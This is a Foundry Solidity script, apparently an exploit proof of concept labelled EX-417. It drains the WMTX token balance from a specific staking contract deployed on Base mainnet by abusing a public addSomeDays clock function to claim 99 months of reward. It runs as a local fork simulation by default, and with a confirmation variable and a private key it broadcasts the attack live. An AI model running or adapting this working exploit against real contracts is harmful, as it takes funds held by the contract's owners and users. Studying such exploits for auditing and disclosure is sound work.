// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20 {
    function balanceOf(address who) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
}

interface IWMTTestnetStaking {
    function stake(uint256 amount) external;
    function unstake() external;
    function addSomeDays(uint256 daysToAdd) external;
    function calculateReward(address user) external view returns (uint256);
    function stakes(address user) external view returns (uint256 startTime, uint256 amount, uint256 rewardDebt);
    function totalStake() external view returns (uint256);
    function getCurrentTimePublic() external view returns (uint256);
    function paused() external view returns (bool);
    function owner() external view returns (address);
    function stakingDeadline() external view returns (uint256);
}

/// @notice Guarded Foundry script for EX-417 (World Mobile Token legacy Base
/// WMTStakingContractTestnet public-clock drain).
/// Default mode (CONFIRM_BROADCAST != YES) is a read-only local fork simulation
/// (no broadcast, no real funds; WMTX principal is model-funded via vm.store).
/// Broadcast requires CONFIRM_BROADCAST=YES and PRIVATE_KEY in env; keys are never printed.
contract WorldMobileDrain is Script {
    uint256 constant BASE_CHAIN_ID = 8453;
    address constant TESTNET = 0x82cD8918aeB4FbCF859A0aBF18D9384DD3EFF429;
    address constant WMTX = 0x3e31966d4f81C72D2a55310A6365A56A4393E98D;
    uint256 constant TESTNET_CODE_SIZE = 8651;
    bytes32 constant TESTNET_CODEHASH = 0xff935934b30ef2d2ef7b37f5642b681ad1026d8799bb5dfdf968e70b8a2d0622;
    bytes32 constant WMTX_CODEHASH = 0x97a923a5593da15eb8c3e316b40b96efedc8ce27225c4d613c4248d5501b0983;
    uint256 constant STAKE_AMOUNT = 10_784_247; // 10.784247 WMTX (6 decimals)
    uint256 constant EXPECTED_EXCESS = 5_492_368; // pre-existing WMTX balance at pin 77432197
    uint256 constant SECONDS_IN_MONTH = 30 days;

    function _advanceAndUnstake(address attacker) internal {
        (uint256 startTime, uint256 amount,) = IWMTTestnetStaking(TESTNET).stakes(attacker);
        require(startTime > 0 && amount == STAKE_AMOUNT, "stake missing");
        uint256 target = startTime + 99 * SECONDS_IN_MONTH;
        uint256 nowT = IWMTTestnetStaking(TESTNET).getCurrentTimePublic();
        uint256 daysToAdd = nowT < target ? ((target - nowT) / 1 days) + 1 : 0;
        if (daysToAdd > 0) {
            IWMTTestnetStaking(TESTNET).addSomeDays(daysToAdd);
        }
        require(
            (IWMTTestnetStaking(TESTNET).getCurrentTimePublic() - startTime) / SECONDS_IN_MONTH == 99,
            "completeMonths != 99"
        );
        uint256 reward = IWMTTestnetStaking(TESTNET).calculateReward(attacker);
        require(reward == EXPECTED_EXCESS, "unexpected reward");
        IWMTTestnetStaking(TESTNET).unstake();
    }

    function run() external {
        require(block.chainid == BASE_CHAIN_ID, "wrong chain: expected Base 8453");
        require(address(TESTNET).code.length == TESTNET_CODE_SIZE, "testnet code size changed");
        require(keccak256(address(TESTNET).code) == TESTNET_CODEHASH, "testnet codehash changed");
        require(keccak256(address(WMTX).code) == WMTX_CODEHASH, "WMTX codehash changed");
        require(!IWMTTestnetStaking(TESTNET).paused(), "ABORT: contract paused");
        require(IWMTTestnetStaking(TESTNET).stakingDeadline() == 0, "ABORT: staking deadline active");
        require(IWMTTestnetStaking(TESTNET).totalStake() == 0, "ABORT: totalStake nonzero");
        uint256 excess = IERC20(WMTX).balanceOf(TESTNET);
        require(excess == EXPECTED_EXCESS, "ABORT: contract excess balance changed (already drained?)");

        console2.log("chainid", block.chainid);
        console2.log("testnet", TESTNET);
        console2.log("WMTX", WMTX);
        console2.log("WMTX excess at testnet (base units)", excess);
        console2.log("totalStake", IWMTTestnetStaking(TESTNET).totalStake());
        console2.log("getCurrentTimePublic", IWMTTestnetStaking(TESTNET).getCurrentTimePublic());
        console2.log("paused", IWMTTestnetStaking(TESTNET).paused());

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string("NO"));
        bool live = keccak256(bytes(confirm)) == keccak256(bytes("YES"));
        address attacker;

        if (live) {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            attacker = vm.addr(pk);
            require(IERC20(WMTX).balanceOf(attacker) >= STAKE_AMOUNT, "ABORT: attacker needs >= 10.784247 WMTX");
            console2.log("BROADCAST attacker", attacker);
            console2.log("attacker WMTX before", IERC20(WMTX).balanceOf(attacker));
            vm.startBroadcast(pk);
            IERC20(WMTX).approve(TESTNET, STAKE_AMOUNT);
            IWMTTestnetStaking(TESTNET).stake(STAKE_AMOUNT);
            _advanceAndUnstake(attacker);
            vm.stopBroadcast();
        } else {
            attacker = vm.envOr("ATTACKER_ADDRESS", address(0xBEEF));
            // Model funding ONLY in local dry-run. No real funds are moved.
            vm.store(
                WMTX,
                keccak256(abi.encode(attacker, uint256(0))),
                bytes32(uint256(12_000_000))
            );
            require(IERC20(WMTX).balanceOf(attacker) == 12_000_000, "model funding failed");
            vm.deal(attacker, 1 ether);
            console2.log("DRY-RUN attacker (model-funded with 12 WMTX)", attacker);
            // Local fork simulation only (no broadcast collector, so cheat-funded state is visible).
            vm.startPrank(attacker);
            IERC20(WMTX).approve(TESTNET, STAKE_AMOUNT);
            IWMTTestnetStaking(TESTNET).stake(STAKE_AMOUNT);
            _advanceAndUnstake(attacker);
            vm.stopPrank();
            console2.log("DRY-RUN attacker WMTX after", IERC20(WMTX).balanceOf(attacker));
            console2.log("testnet WMTX after", IERC20(WMTX).balanceOf(TESTNET));
            require(IERC20(WMTX).balanceOf(TESTNET) == 0, "testnet not fully drained");
        }
    }
}
